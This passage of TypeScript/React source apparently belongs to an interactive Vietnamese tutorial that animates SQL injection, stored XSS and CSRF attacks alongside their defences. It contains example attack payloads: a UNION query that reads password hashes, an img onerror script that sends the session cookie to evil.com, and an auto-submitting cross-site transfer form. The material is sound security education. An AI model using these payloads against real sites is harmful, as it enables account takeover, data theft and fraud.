              Phản xạ đầu tiên là <code>q.replace(/'/g, "''")</code>. Nó chặn được payload này, nhưng bạn phải nhớ làm ở <b>mọi</b> chỗ,
              đúng cho <b>mọi</b> ngữ cảnh: số không có nháy (<code>user_id = " + id</code> → <code>1 OR 1=1</code>), tên cột trong{' '}
              <code>ORDER BY</code>, <code>LIKE</code> với <code>%</code>, bảng mã ký tự lạ... Chỉ cần quên một chỗ.
            </p>
            <p>
              Lời giải đúng là đừng để dữ liệu đi qua parser SQL. Bật Inputs "Bật phòng thủ" để xem parameterized query làm điều đó thế
              nào.
            </p>
          </>
        ),
        code: 'routes:@goodFn',
        log: log.app('fix: dùng $1, $2 thay vì nối chuỗi'),
      },
      (s) => {
        s.pkt = null;
        s.active = [];
      },
    );
  } else {
    r.step(
      {
        title: 'Parse: Postgres nhận câu SQL trước, chưa có dữ liệu',
        note: (
          <>
            <p>
              Có tham số tách riêng nên driver dùng <b>extended query protocol</b>. Message đầu tiên là <b>Parse ('P')</b>: chỉ
              có câu SQL với chỗ trống <code>$1</code>, <code>$2</code>. Postgres parse và lập kế hoạch ngay lúc này. Cấu trúc câu đã{' '}
              <b>chốt cứng</b>: một SELECT, một WHERE với hai phép so sánh.
            </p>
          </>
        ),
        code: at('postgres-wire.txt', 'P  SELECT'),
        log: log.net('→ Postgres: Parse "...user_id = $1 AND code = $2"'),
      },
      (s) => {
        s.active = ['server', 'db'];
        s.st.server = { text: 'db.query(text, [values])', tone: 'app' };
        s.st.db = { text: 'parse + lập kế hoạch', tone: 'kernel' };
        s.pkt = { key: 'q', at: 1.5, layers: [{ text: 'PG Parse', tone: 'kernel' }, { text: '…code = $2', tone: 'dns' }], caption: 'chỉ có SQL, chưa có dữ liệu' };
        s.right = panel('Parse: cấu trúc câu đã chốt', 'kernel', [
          row(g('P ', 'muted'), 'SELECT code, total FROM orders WHERE user_id = ', g('$1', 'dns', true), ' AND code = ', g('$2', 'dns', true)),
          '',
          row(g('SELECT ', 'kernel'), 'code, total ', g('FROM ', 'kernel'), 'orders'),
          row(g('  WHERE ', 'kernel'), 'user_id = ', g('<giá trị 1>', 'dns'), g(' AND ', 'kernel'), 'code = ', g('<giá trị 2>', 'dns')),
        ]);
      },
    );

    r.step(
      {
        title: 'Bind: payload đi riêng, như một giá trị',
        note: (
          <>
            <p>
              Message <b>Bind ('B')</b> mang các giá trị, mỗi giá trị kèm độ dài byte. Chuỗi <code>{PAYLOAD}</code> được gửi nguyên vẹn,
              nhưng nó <b>không bao giờ đi qua parser SQL</b>. Dấu nháy trong đó chỉ là một ký tự như mọi ký tự khác.
            </p>
            <p>
              Đây là câu trả lời cho câu hỏi "vì sao parameterized query chặn được SQL injection": không phải nhờ escape khéo, mà vì
              code và dữ liệu đi trên hai kênh khác nhau.
            </p>
          </>
        ),
        code: range('postgres-wire.txt', 'B  $1', "$2 = '''"),
        log: log.net(`→ Postgres: Bind $1='42', $2=<${PAYLOAD.length} byte>`),
      },
      (s) => {
        s.pkt = { key: 'b', at: 1.5, layers: [{ text: 'PG Bind', tone: 'kernel' }, { text: "$2 = ' UNION…", tone: 'app' }], caption: 'chỉ là dữ liệu' };
        s.right = panel('Bind: giá trị đi riêng', 'ok', [
          row(g('P ', 'muted'), 'SELECT code, total FROM orders WHERE user_id = ', g('$1', 'dns', true), ' AND code = ', g('$2', 'dns', true)),
          row(g('B ', 'muted'), g('$1', 'dns'), ' = ', g('42', 'app', true)),
          row('  ', g('$2', 'dns'), ' = ', g(PAYLOAD, 'app', true)),
          '',
          row(g(`$2 là MỘT chuỗi ${PAYLOAD.length} ký tự, không phải SQL`, 'ok')),
        ]);
      },
    );

    r.step(
      {
        title: 'Execute: tìm đơn có mã đúng bằng chuỗi lạ đó',
        note: (
          <p>
            Postgres chạy kế hoạch đã có: tìm đơn của user 42 có <code>code</code> bằng đúng chuỗi 42 ký tự kia. Không đơn nào có mã như
            vậy, kết quả <b>0 dòng</b>. Bảng users không hề được đụng tới.
          </p>
        ),
        code: at('postgres-wire.txt', 'E  (chạy'),
        log: log.ok('0 rows'),
      },
      (s) => {
        s.active = ['db', 'server'];
        s.st.db = { text: '0 dòng khớp', tone: 'ok' };
        s.pkt = { key: 'rows', at: 1.5, layers: [{ text: 'PG 0 rows', tone: 'kernel' }], caption: 'không có đơn nào' };
        s.left = panel('Kết quả truy vấn', 'ok', [row(g('code', 'muted'), g('             total', 'muted')), row(g('(0 dòng)', 'muted'))]);
      },
    );

    r.step(
      {
        title: 'API trả [] cho kẻ tấn công',
        note: (
          <p>
            Kẻ tấn công nhận mảng rỗng. Không lỗi cú pháp, không gợi ý nào để dò tiếp. Lớp phòng thủ chính đã chặn hoàn toàn. Mọi ORM và
            query builder tử tế (Prisma, Knex, TypeORM, Sequelize) đều sinh query dạng này, miễn là bạn không dùng hàm "raw" kèm nối
            chuỗi.
          </p>
        ),
        code: 'routes:@json',
        log: log.ok('200 → []'),
      },
      (s) => {
        s.active = ['server', 'hacker'];
        s.st.hacker = { text: 'nhận [] , bó tay', tone: 'muted' };
        s.st.server = { text: '200 OK []', tone: 'ok' };
        s.pkt = { key: 'resp', at: 0.5, layers: ['HTTP 200', { text: '[]', tone: 'ok' }], caption: 'không lộ gì' };
        s.layers[0].st = 'hit';
        s.verdict = { text: 'tấn công BỊ CHẶN', tone: 'ok' };
      },
    );

    r.step(
      {
        title: 'Lớp 2: role DB chỉ có quyền tối thiểu',
        note: (
          <>
            <p>
              Giả sử ở một góc khác của code vẫn còn một câu nối chuỗi bị bỏ sót. Nếu service tìm kiếm kết nối DB bằng role{' '}
              <code>orders_reader</code> chỉ có <code>SELECT ON orders</code>, vế UNION sẽ thất bại:{' '}
              <code>permission denied for table users</code>.
            </p>
            <p>Đó là "phòng thủ nhiều lớp": lớp đầu sai thì lớp sau giới hạn thiệt hại. Đừng để app chạy bằng user postgres (superuser).</p>
          </>
        ),
        code: range('postgres-wire.txt', 'CREATE ROLE', 'GRANT SELECT'),
        log: log.ok('ERROR: permission denied for table users'),
      },
      (s) => {
        s.pkt = null;
        s.active = ['db'];
        s.st.db = { text: 'quyền: chỉ orders', tone: 'ok' };
        s.layers[1].st = 'hit';
        s.right = panel('Nếu còn sót một câu nối chuỗi', 'ok', [
          row(g("…code = '' ", 'muted'), g('UNION SELECT email, pw_hash FROM users', 'danger', true), g('--', 'muted')),
          '',
          row(g('ERROR: permission denied for table users', 'ok')),
          row(g('role orders_reader: SELECT ON orders', 'muted')),
        ]);
      },
    );
  }

  r.step(
    {
      title: 'Tổng kết: tách code khỏi dữ liệu',
      note: (
        <p>
          SQL injection xảy ra khi dữ liệu được ghép vào chuỗi rồi đưa cho parser. Parameterized query gửi câu SQL (Parse) và giá trị
          (Bind) riêng, nên dữ liệu không bao giờ thành code. Thử {def ? 'tắt' : 'bật'} "Bật phòng thủ" để so sánh, hoặc đổi sang XSS /
          CSRF: cùng một ý tưởng "dữ liệu bị hiểu nhầm thành lệnh" hoặc "trình duyệt tự gửi quyền của bạn".
        </p>
      ),
      log: def ? log.ok('SQLi: bị chặn bởi parameterized query') : log.warn('SQLi: lộ bảng users'),
    },
    (s) => {
      s.pkt = null;
      s.active = [];
      s.left = DB_PANEL;
    },
  );
}

/* ---------- 2. Stored XSS ---------- */

function buildXss(r: R, def: boolean) {
  const cookieFlags = def ? 'HttpOnly; Secure; SameSite=Lax' : '(không cờ nào)';
  r.step(
    {
      title: 'Blog có ô bình luận, nạn nhân đang đăng nhập',
      note: (
        <>
          <p>
            Trang <code>blog.vn/post/1</code> hiện các bình luận. Nạn nhân đã đăng nhập, trình duyệt giữ cookie phiên{' '}
            <code>sid=9f2c…</code> với cờ: <b>{cookieFlags}</b>.
          </p>
          <p>
            <b>Stored XSS</b>: kẻ tấn công lưu một đoạn HTML độc vào DB; mỗi người mở trang sau đó đều chạy nó, trong origin của blog.vn,
            với mọi quyền của họ.
          </p>
        </>
      ),
      code: def ? 'routes:@cookieGood' : 'routes:@cookieBad',
      log: log.app(`Set-Cookie: sid=9f2c…; ${cookieFlags}`),
    },
    (s) => {
      s.st = {
        hacker: { text: 'chưa làm gì', tone: 'muted' },
        server: { text: '1 bình luận cũ', tone: 'muted' },
        victim: { text: 'cookie sid=9f2c…', tone: 'net' },
        evil: { text: 'đang chờ', tone: 'muted' },
      };
      s.left = panel('Bảng comments (DB)', 'kernel', [row(g('id', 'muted'), g('  body', 'muted')), ' 1  Bài viết hay quá!']);
      s.right = panel('Cookie jar của nạn nhân (blog.vn)', 'net', [
        row('sid = ', g('9f2c41d8e0…', 'net', true)),
        row(g('cờ: ', 'muted'), def ? g('HttpOnly; Secure; SameSite=Lax', 'ok') : g('(không có HttpOnly)', 'danger')),
        '',
        row(g(def ? 'JS trên trang KHÔNG đọc được cookie này' : 'document.cookie đọc được cookie này', def ? 'ok' : 'danger')),
      ]);
    },
  );

  r.step(
    {
      title: 'Kẻ tấn công gửi bình luận chứa HTML',
      note: (
        <p>
          Thay vì chữ, hắn gửi một thẻ <code>&lt;img&gt;</code> trỏ tới ảnh không tồn tại, kèm <code>onerror</code>: đoạn JS gửi{' '}
          <code>document.cookie</code> sang evil.com. Dùng <code>img onerror</code> thay vì <code>&lt;script&gt;</code> vì nó chạy được cả
          khi HTML được chèn bằng <code>innerHTML</code>.
        </p>
      ),
      code: at('attacker.txt', '<img src=x onerror'),
      log: log.net('POST /comments body=<img src=x onerror=…>'),
    },
    (s) => {
      s.active = ['hacker', 'server'];
      s.st.hacker = { text: 'POST bình luận độc', tone: 'danger' };
      s.pkt = { key: 'post', at: 0.5, layers: ['HTTP POST /comments', { text: '<img onerror=…>', tone: 'danger' }], caption: 'bình luận = HTML + JS' };
    },
  );

  r.step(
    {
      title: 'Server lưu nguyên văn vào DB',
      note: (
        <>
          <p>
            Câu INSERT dùng <code>$1</code> nên không có SQL injection. Server lưu nguyên văn chuỗi. Điều này <b>không sai</b>: DB không
            phải HTML, và bạn không biết trước dữ liệu sẽ được hiện ở đâu (HTML, JSON, CSV, app mobile...).
          </p>
          <p>
            Quy tắc: lưu dữ liệu thô, <b>escape lúc xuất ra</b> theo đúng ngữ cảnh. Escape lúc lưu dễ dẫn tới escape hai lần hoặc quên
            ngữ cảnh khác.
          </p>
        </>
      ),
      code: 'routes:@commentPost',
      log: log.app('INSERT INTO comments(body) VALUES ($1)'),
    },
    (s) => {
      s.active = ['server'];
      s.pkt = null;
      s.st.server = { text: '2 bình luận', tone: 'app' };
      s.st.hacker = { text: 'chờ nạn nhân', tone: 'danger' };
      s.left = panel('Bảng comments (DB)', 'kernel', [
        row(g('id', 'muted'), g('  body', 'muted')),
        ' 1  Bài viết hay quá!',
        row(' 2  ', g(XSS, 'danger', true)),
      ]);
    },
  );

  r.step(
    {
      title: 'Nạn nhân mở bài viết',
      note: (
        <p>
          Nạn nhân vào <code>/post/1</code>, trình duyệt tự gửi kèm cookie <code>sid</code>. Server đọc các bình luận từ DB để dựng HTML.
          {def
            ? ' Lần này mỗi bình luận đi qua escapeHtml() và response có thêm header Content-Security-Policy.'
            : ' Mỗi bình luận được dán thẳng vào giữa thẻ <p>.'}
        </p>
      ),
      code: def ? 'routes:@renderGood' : 'routes:@renderBad',
      log: log.net('GET /post/1 (Cookie: sid=9f2c…)'),
    },
    (s) => {
      s.active = ['victim', 'server'];
      s.st.victim = { text: 'GET /post/1', tone: 'net' };
      s.pkt = { key: 'get', at: 1.5, layers: ['HTTP GET /post/1', { text: 'Cookie: sid', tone: 'net' }], caption: 'request bình thường' };
    },
  );

  if (!def) {
    r.step(
      {
        title: 'HTML trả về chứa nguyên thẻ img độc',
        note: (
          <p>
            <code>"&lt;p&gt;" + c.body + "&lt;/p&gt;"</code> lại là nối chuỗi, lần này vào HTML. Trình duyệt nhận một tài liệu mà trong
            đó bình luận của kẻ tấn công là <b>thẻ HTML thật</b>, không phải chữ. Cùng một lỗi với SQL injection: dữ liệu đặt vào chỗ của
            code.
          </p>
        ),
        code: 'routes:@renderBad',
        log: log.warn('200 text/html: <p><img src=x onerror=…></p>'),
      },
      (s) => {
        s.active = ['server', 'victim'];
        s.st.server = { text: 'chèn thô vào HTML', tone: 'danger' };
        s.pkt = { key: 'html', at: 1.5, layers: ['HTTP 200 text/html', { text: '<img onerror>', tone: 'danger' }], caption: 'không escape' };
        s.left = panel('HTML trình duyệt nhận', 'danger', [
          '<article>…nội dung bài…</article>',
          '<p>Bài viết hay quá!</p>',
          row('<p>', g(XSS, 'danger', true), '</p>'),
        ]);
      },
    );

    r.step(
      {
        title: 'Ảnh lỗi → onerror chạy JS trong origin blog.vn',
        note: (
          <>
            <p>
              Trình duyệt thử tải ảnh <code>x</code>, thất bại, nên gọi <code>onerror</code>. Đoạn JS này chạy như thể do chính blog.vn
              viết: cùng origin, đọc được DOM, gọi được API với quyền của nạn nhân, và đọc được <code>document.cookie</code> vì cookie không
              có cờ HttpOnly.
            </p>
          </>
        ),
        code: at('attacker.txt', '<img src=x onerror'),
        log: log.warn('document.cookie = "sid=9f2c41d8e0…"'),
      },
      (s) => {
        s.active = ['victim'];
        s.pkt = null;
        s.st.victim = { text: 'JS lạ đang chạy!', tone: 'danger' };
        s.right = panel('Cookie jar của nạn nhân (blog.vn)', 'danger', [
          row('sid = ', g('9f2c41d8e0…', 'danger', true)),
          row(g('cờ: ', 'muted'), g('(không có HttpOnly)', 'danger')),
          '',
          row(g('> document.cookie', 'muted')),
          row(g("'sid=9f2c41d8e0…'", 'danger')),
        ]);
      },
    );

    r.step(
      {
        title: 'Cookie bay sang evil.com',
        note: (
          <p>
            <code>fetch('https://evil.com/c?sid=9f2c…')</code>. Same-origin policy chặn đọc response từ evil.com, nhưng không chặn{' '}
            <b>gửi</b> request đi. Server của kẻ tấn công chỉ cần ghi log query string là có cookie.
          </p>
        ),
        code: at('attacker.txt', '<img src=x onerror'),
        log: log.warn('GET https://evil.com/c?sid=9f2c41d8e0…'),
      },
      (s) => {
        s.active = ['victim', 'evil'];
        s.st.evil = { text: 'đã nhận sid!', tone: 'danger' };
        s.pkt = { key: 'steal', at: 2.5, layers: ['HTTP GET /c', { text: '?sid=9f2c…', tone: 'danger' }], caption: 'cookie bị đánh cắp' };
        s.left = panel('Access log của evil.com', 'danger', [row(g('GET /c?sid=9f2c41d8e0… ', 'danger', true)), row(g('Referer: https://blog.vn/post/1', 'muted'))]);
      },
    );

    r.step(
      {
        title: 'Kẻ tấn công dùng cookie: chiếm phiên',
        note: (
          <>
            <p>
              Hắn đặt <code>Cookie: sid=9f2c…</code> vào trình duyệt của mình (hoặc <code>curl -H</code>). Server tra session thấy hợp
              lệ và coi hắn là nạn nhân: đọc tin nhắn, đổi email, đổi mật khẩu. Không cần biết mật khẩu, không qua được 2FA cũng chẳng
              sao vì 2FA đã làm xong lúc nạn nhân đăng nhập.
            </p>
          </>
        ),
        code: 'routes:@cookieBad',
        log: log.warn('GET /account (Cookie: sid=9f2c…) → 200, user=nạn nhân'),
      },
      (s) => {
        s.active = ['hacker', 'server'];
        s.st.hacker = { text: 'đăng nhập bằng sid lấy cắp', tone: 'danger' };
        s.st.server = { text: 'sid hợp lệ → nạn nhân', tone: 'danger' };
        s.pkt = { key: 'hijack', at: 0.5, layers: ['HTTP GET /account', { text: 'Cookie: sid=9f2c…', tone: 'danger' }], caption: 'session hijacking' };
        s.layers = s.layers.map((l) => ({ ...l, st: 'miss' }));
        s.verdict = { text: 'tấn công THÀNH CÔNG', tone: 'danger' };
      },
    );
  } else {
    r.step(
      {
        title: 'Lớp 1: escapeHtml biến thẻ thành chữ',
        note: (
          <>
            <p>
              Hàm escape HTML (Node <code>escapeHtml</code>, Go <code>html.EscapeString</code>, Spring <code>HtmlUtils.htmlEscape</code>, .NET <code>WebUtility.HtmlEncode</code>) thay 5 ký tự đặc biệt: <code>&lt;</code> → <code>&amp;lt;</code>, <code>&gt;</code> →{' '}
              <code>&amp;gt;</code>, <code>"</code> → <code>&amp;quot;</code>, <code>'</code> → <code>&amp;#39;</code>,{' '}
              <code>&amp;</code> → <code>&amp;amp;</code>. Trình duyệt sẽ hiển thị các ký tự đó thay vì hiểu chúng là cú pháp HTML.
            </p>
            <p>
              Thực tế bạn hiếm khi gọi tay: React (<code>{'{c.body}'}</code>), EJS (<code>&lt;%= %&gt;</code>), Handlebars (
              <code>{'{{ }}'}</code>) đều tự escape. Lỗ hổng thường đến từ các "cửa thoát": <code>dangerouslySetInnerHTML</code>,{' '}
              <code>&lt;%- %&gt;</code>, <code>{'{{{ }}}'}</code>, <code>v-html</code>, <code>el.innerHTML = ...</code>.
            </p>
          </>
        ),
        code: 'routes:@renderGood',
        log: log.ok('200 text/html: <p>&lt;img src=x onerror=…&gt;</p>'),
      },
      (s) => {
        s.active = ['server', 'victim'];
        s.st.server = { text: 'escape + CSP', tone: 'ok' };
        s.pkt = { key: 'html', at: 1.5, layers: ['HTTP 200 text/html', { text: '&lt;img…&gt;', tone: 'ok' }], caption: 'đã escape' };
        s.left = panel('HTML trình duyệt nhận', 'ok', [
          '<article>…nội dung bài…</article>',
          '<p>Bài viết hay quá!</p>',
          row('<p>', g(XSS_ESC, 'ok', true), '</p>'),
        ]);
      },
    );

    r.step(
      {
        title: 'Trình duyệt hiện bình luận như một dòng chữ',
        note: (
          <p>
            Nạn nhân thấy trên màn hình đúng dòng chữ <code>&lt;img src=x onerror="fetch(…)"&gt;</code>. Không có thẻ img nào được tạo,
            không có JS nào chạy. Dữ liệu vẫn chỉ là dữ liệu.
          </p>
        ),
        code: 'routes:@send',
        log: log.ok('DOM: <p> chứa text node, không có <img>'),
      },
      (s) => {
        s.active = ['victim'];
        s.pkt = null;
        s.st.victim = { text: 'thấy chữ, không chạy JS', tone: 'ok' };
        s.layers[0].st = 'hit';
        s.right = panel('Nạn nhân nhìn thấy', 'ok', [
          'Bài viết hay quá!',
          row(g(XSS, 'muted')),
          '',
          row(g('↑ chỉ là chữ trên màn hình', 'ok')),
        ]);
      },
    );

    r.step(
      {
        title: 'Lớp 2: CSP chặn khi lỡ quên escape',
        note: (
          <>
            <p>
              Giả sử một trang khác (trang admin, email template) quên escape và thẻ img lọt vào DOM. Header{' '}
              <code>Content-Security-Policy: script-src 'self'</code> cấm mọi JS inline, kể cả thuộc tính <code>onerror</code>. Thêm{' '}
              <code>connect-src 'self'</code> thì <code>fetch</code> sang evil.com cũng bị chặn.
            </p>
            <p className="muted">
              CSP là lưới an toàn, không thay được escape: nó chỉ hiệu quả khi không có <code>'unsafe-inline'</code>, và cần dọn hết script
              inline của chính bạn (dùng nonce hoặc file .js riêng).
            </p>
          </>
        ),
        code: 'routes:@csp',
        log: log.ok("CSP: Refused to execute inline event handler (script-src 'self')"),
      },
      (s) => {
        s.st.victim = { text: 'CSP chặn onerror', tone: 'ok' };
        s.layers[1].st = 'hit';
        s.right = panel('Console trình duyệt (trang lỡ quên escape)', 'ok', [
          row(g('Refused to execute inline event handler', 'ok')),
          row(g("because it violates CSP: script-src 'self'", 'ok')),
          '',
          row(g("Refused to connect to 'https://evil.com/c'", 'ok')),
          row(g("(connect-src 'self')", 'muted')),
        ]);
      },
    );

    r.step(
      {
        title: 'Lớp 3: HttpOnly, JS không đọc được cookie',
        note: (
          <>
            <p>
              Giả sử tệ hơn nữa: cả escape lẫn CSP đều thủng và JS lạ chạy được. Cookie có cờ <b>HttpOnly</b> nên{' '}
              <code>document.cookie</code> không thấy <code>sid</code>. Trình duyệt vẫn gửi nó kèm request, nhưng script không lấy ra được
              để gửi đi nơi khác.
            </p>
            <p>
              Lưu ý: HttpOnly chỉ chặn <b>trộm</b> cookie. Script độc vẫn có thể gọi API ngay trên trang (fetch cùng origin, cookie tự đi
              kèm) để làm việc thay nạn nhân. Vì vậy lớp 1 vẫn là quan trọng nhất.
            </p>
          </>
        ),
        code: 'routes:@cookieGood',
        log: log.ok('document.cookie = "" (sid là HttpOnly)'),
      },
      (s) => {
        s.layers[2].st = 'hit';
        s.st.evil = { text: 'không nhận được gì', tone: 'muted' };
        s.left = panel('Console: script lạ thử đọc cookie', 'ok', [row(g('> document.cookie', 'muted')), row(g("''", 'ok')), '', row(g('sid có HttpOnly: chỉ trình duyệt gửi đi,', 'ok')), row(g('JS không đọc được', 'ok'))]);
        s.right = panel('Cookie jar của nạn nhân (blog.vn)', 'ok', [
          row('sid = ', g('9f2c41d8e0…', 'net', true)),
          row(g('cờ: ', 'muted'), g('HttpOnly; Secure; SameSite=Lax', 'ok')),
          '',
          row(g('evil.com: chưa nhận được request nào', 'muted')),
        ]);
        s.verdict = { text: 'tấn công BỊ CHẶN', tone: 'ok' };
      },
    );
  }

  r.step(
    {
      title: 'Tổng kết: escape theo ngữ cảnh khi xuất ra',
      note: (
        <p>
          XSS là "HTML injection": dữ liệu người dùng được trình duyệt hiểu thành thẻ và script. Chống chính là escape lúc xuất (template
          tự escape), thêm CSP làm lưới an toàn và HttpOnly để cookie không bị trộm. Thử {def ? 'tắt' : 'bật'} "Bật phòng thủ", hoặc đổi
          sang CSRF: ở đó kẻ tấn công không cần đọc cookie mà vẫn dùng được nó.
        </p>
      ),
      log: def ? log.ok('XSS: escape + CSP + HttpOnly') : log.warn('XSS: phiên của nạn nhân bị chiếm'),
    },
    (s) => {
      s.pkt = null;
      s.active = [];
    },
  );
}

/* ---------- 3. CSRF ---------- */

function buildCsrf(r: R, def: boolean) {
  const flags = def ? 'HttpOnly; Secure; SameSite=Lax' : 'SameSite=None; Secure';
  r.step(
    {
      title: 'Nạn nhân đang đăng nhập bank.vn',
      note: (
        <>
          <p>
            Nạn nhân đăng nhập <code>bank.vn</code> sáng nay và chưa đăng xuất. Trình duyệt giữ cookie <code>sid</code> với cờ{' '}
            <b>{flags}</b>.
            {def
              ? ' Form chuyển tiền thật của bank.vn có thêm một ô ẩn _csrf chứa token ngẫu nhiên gắn với session.'
              : ' Server chỉ dựa vào cookie để biết ai đang gửi request.'}
          </p>
          <p className="muted">
            {def
              ? 'SameSite=Lax: cookie chỉ đi kèm request từ chính site bank.vn, hoặc khi người dùng bấm link (GET điều hướng) từ site khác.'
              : 'SameSite=None: cookie đi kèm MỌI request tới bank.vn, bất kể trang nào gây ra request. (Trình duyệt cũ, hoặc Firefox/Safari khi không đặt SameSite, cũng cư xử gần như vậy.)'}
          </p>
        </>
      ),
      code: def ? 'routes:@cookieGood' : 'routes:@cookieBad',
      log: log.app(`cookie bank.vn: sid=7a1e…; ${flags}`),
    },
    (s) => {
      s.st = {
        evil: { text: 'trang bẫy đã sẵn', tone: 'danger' },
        victim: { text: 'cookie sid=7a1e…', tone: 'net' },
        bank: { text: 'số dư nạn nhân: 80tr', tone: 'muted' },
      };
      s.left = panel('Cookie jar của nạn nhân', 'net', [
        row(g('bank.vn', 'net'), '  sid = ', g('7a1e93c0…', 'net', true)),
        row(g('cờ: ', 'muted'), def ? g('HttpOnly; Secure; SameSite=Lax', 'ok') : g('SameSite=None; Secure', 'danger')),
        ...(def ? [row(g('session.csrf = ', 'muted'), g('c3b9f0…e71a (32 byte)', 'dns'))] : []),
      ]);
      s.right = panel('Tài khoản ở bank.vn', 'app', ['nạn nhân   80.000.000 ₫', 'hacker-acc          0 ₫']);
    },
  );

  r.step(
    {
      title: 'Nạn nhân mở link "nhận quà" tới evil.com',
      note: (
        <p>
          Một email hoặc tin nhắn: "Bạn trúng iPhone, bấm vào đây". Nạn nhân mở <code>https://evil.com/gift.html</code> ở tab mới. Kẻ tấn
          công không cần mật khẩu, không cần XSS trên bank.vn, cũng không cần đọc cookie.
        </p>
      ),
      code: at('attacker.txt', '<h1>Chúc mừng!'),
      log: log.net('GET https://evil.com/gift.html'),
    },
    (s) => {
      s.active = ['victim', 'evil'];
      s.st.victim = { text: 'mở evil.com/gift.html', tone: 'net' };
      s.pkt = { key: 'gift', at: 0.5, layers: ['HTTP GET /gift.html'], caption: 'trang trông vô hại' };
    },
  );

  r.step(
    {
      title: 'Trang bẫy chứa form ẩn trỏ tới bank.vn',
      note: (
        <p>
          HTML trả về có một <code>&lt;form method="POST" action="https://bank.vn/transfer"&gt;</code> với các ô ẩn{' '}
          <code>to=hacker-acc</code>, <code>amount=50000000</code>, và một dòng script tự <code>submit()</code> ngay khi tải xong. Gửi form
          sang domain khác là việc HTML cho phép từ những năm 90; same-origin policy không cấm điều này.
        </p>
      ),
      code: range('attacker.txt', '<form id="f"', 'document.getElementById("f").submit()'),
      log: log.warn('evil.com: form tự submit tới bank.vn/transfer'),
    },
    (s) => {
      s.active = ['evil', 'victim'];
      s.st.evil = { text: 'trả form tự submit', tone: 'danger' };
      s.pkt = { key: 'gift', at: 0.5, layers: ['HTTP 200', { text: '<form auto-submit>', tone: 'danger' }], caption: 'form ẩn + script' };
    },
  );

  r.step(
    {
      title: 'Trình duyệt gửi POST tới bank.vn',
      note: def ? (
        <>
          <p>
            Form tự submit: một POST <b>cross-site</b> (từ evil.com sang bank.vn). Trình duyệt xét cookie <code>sid</code>: cờ{' '}
            <b>SameSite=Lax</b> chỉ cho phép đi kèm điều hướng GET từ site khác, đây là POST nên cookie <b>bị giữ lại</b>.
          </p>
          <p>Request tới bank.vn không có Cookie nào: với server, đây là một người lạ chưa đăng nhập.</p>
        </>
      ) : (
        <>
          <p>
            Form tự submit. Trình duyệt chuẩn bị POST tới <code>bank.vn</code> và, theo luật cookie, <b>tự đính kèm mọi cookie của
            bank.vn</b>: cookie gắn với domain đích, không quan tâm trang nào gây ra request. Header <code>Origin: https://evil.com</code>{' '}
            cũng có, nhưng server không kiểm.
          </p>
        </>
      ),
      code: at('attacker.txt', 'document.getElementById("f").submit()'),
      log: def ? log.ok('SameSite=Lax: không gửi sid cho POST cross-site') : log.warn('POST bank.vn/transfer + Cookie: sid=7a1e…'),
    },
    (s) => {
      s.active = ['victim', 'bank'];
      s.st.victim = { text: def ? 'POST, không kèm cookie' : 'POST, tự kèm cookie!', tone: def ? 'ok' : 'danger' };
      s.pkt = {
        key: 'post',
        at: 1.5,
        layers: ['HTTP POST /transfer', def ? { text: 'không cookie', tone: 'ok' } : { text: 'Cookie: sid', tone: 'danger' }],
        caption: 'Origin: https://evil.com',
      };
      s.left = panel('Request trình duyệt gửi đi', def ? 'ok' : 'danger', [
        'POST /transfer HTTP/1.1',
        'Host: bank.vn',
        row('Origin: ', g('https://evil.com', 'danger')),
        'Sec-Fetch-Site: cross-site',
        def ? row(g('(không có Cookie: SameSite=Lax chặn)', 'ok')) : row('Cookie: ', g('sid=7a1e93c0…', 'danger', true)),
        'Content-Type: application/x-www-form-urlencoded',
        '',
        'to=hacker-acc&amount=50000000',
      ]);
    },
  );

  if (!def) {
    r.step(
      {
        title: 'Server thấy session hợp lệ và chuyển tiền',
        note: (
          <>
            <p>
              Server tra <code>sid=7a1e…</code>: đúng là nạn nhân, đang đăng nhập. Không có gì phân biệt request này với một lần nạn nhân
              tự bấm nút. Lệnh chuyển 50 triệu được thực hiện.
            </p>
            <p>
              Đó là bản chất CSRF (Cross-Site Request Forgery): kẻ tấn công không lấy được cookie, hắn <b>mượn</b> trình duyệt của nạn
              nhân, nơi cookie tự động được gửi đi.
            </p>
          </>
        ),
        code: 'routes:@auth,@csrfCheck,@transfer',
        log: log.warn('transfer(nạn nhân → hacker-acc, 50.000.000)'),
      },
      (s) => {
        s.active = ['bank'];
        s.pkt = null;
        s.st.bank = { text: 'sid hợp lệ → chuyển tiền', tone: 'danger' };
        s.right = panel('Tài khoản ở bank.vn', 'danger', [
          row('nạn nhân   ', g('30.000.000 ₫', 'danger', true)),
          row('hacker-acc ', g('50.000.000 ₫', 'danger', true)),
        ]);
      },
    );

    r.step(
      {
        title: 'evil.com không đọc được response, và không cần',
        note: (
          <p>
            Response "Đã chuyển" về tới trình duyệt. Same-origin policy ngăn script của evil.com đọc nội dung đó, nhưng tiền đã đi rồi.
            CSRF không cần đọc kết quả: chỉ cần request có <b>tác dụng phụ</b> (chuyển tiền, đổi email, xoá tài khoản).
          </p>
        ),
        code: 'routes:@done',
        log: log.warn('200 "Đã chuyển" (evil.com không đọc được, nhưng không cần)'),
      },
      (s) => {
        s.active = ['bank', 'victim'];
        s.pkt = { key: 'resp', at: 1.5, layers: ['HTTP 200', { text: 'Đã chuyển', tone: 'danger' }], caption: 'tác dụng phụ đã xảy ra' };
        s.st.victim = { text: 'không hay biết gì', tone: 'danger' };
        s.layers = s.layers.map((l) => ({ ...l, st: 'miss' }));
        s.verdict = { text: 'tấn công THÀNH CÔNG', tone: 'danger' };
      },
    );
  } else {
    r.step(
      {
        title: 'Không cookie → 401, chưa tới được lệnh chuyển',
        note: (
          <p>
            Server không thấy <code>sid</code> nên <code>userId</code> trong session rỗng: trả <b>401</b>. Lớp SameSite=Lax đã chặn đứng
            đòn này mà không cần sửa dòng code xử lý nào. Từ 2020, Chrome mặc định coi cookie không ghi SameSite là Lax; nhưng hãy luôn
            ghi rõ, vì Firefox và Safari không làm vậy.
          </p>
        ),
        code: 'routes:@auth',
        log: log.ok('401 Unauthorized'),
      },
      (s) => {
        s.active = ['bank', 'victim'];
        s.st.bank = { text: '401: không có session', tone: 'ok' };
        s.pkt = { key: 'resp', at: 1.5, layers: ['HTTP 401'], caption: 'không có session' };
        s.layers[0].st = 'hit';
      },
    );

    r.step(
      {
        title: 'Nếu đòn đến từ cùng site: SameSite không đủ',
        note: (
          <>
            <p>
              SameSite so sánh <b>site</b> (tên miền gốc), không phải origin. Nếu kẻ tấn công kiểm soát được <code>promo.bank.vn</code>{' '}
              (một subdomain bị chiếm, hoặc trang cho người dùng tự đăng nội dung), request từ đó sang <code>bank.vn</code> là{' '}
              <b>same-site</b> và cookie vẫn được gửi. Request lại tới server, lần này có <code>sid</code>.
            </p>
          </>
        ),
        code: 'routes:@auth',
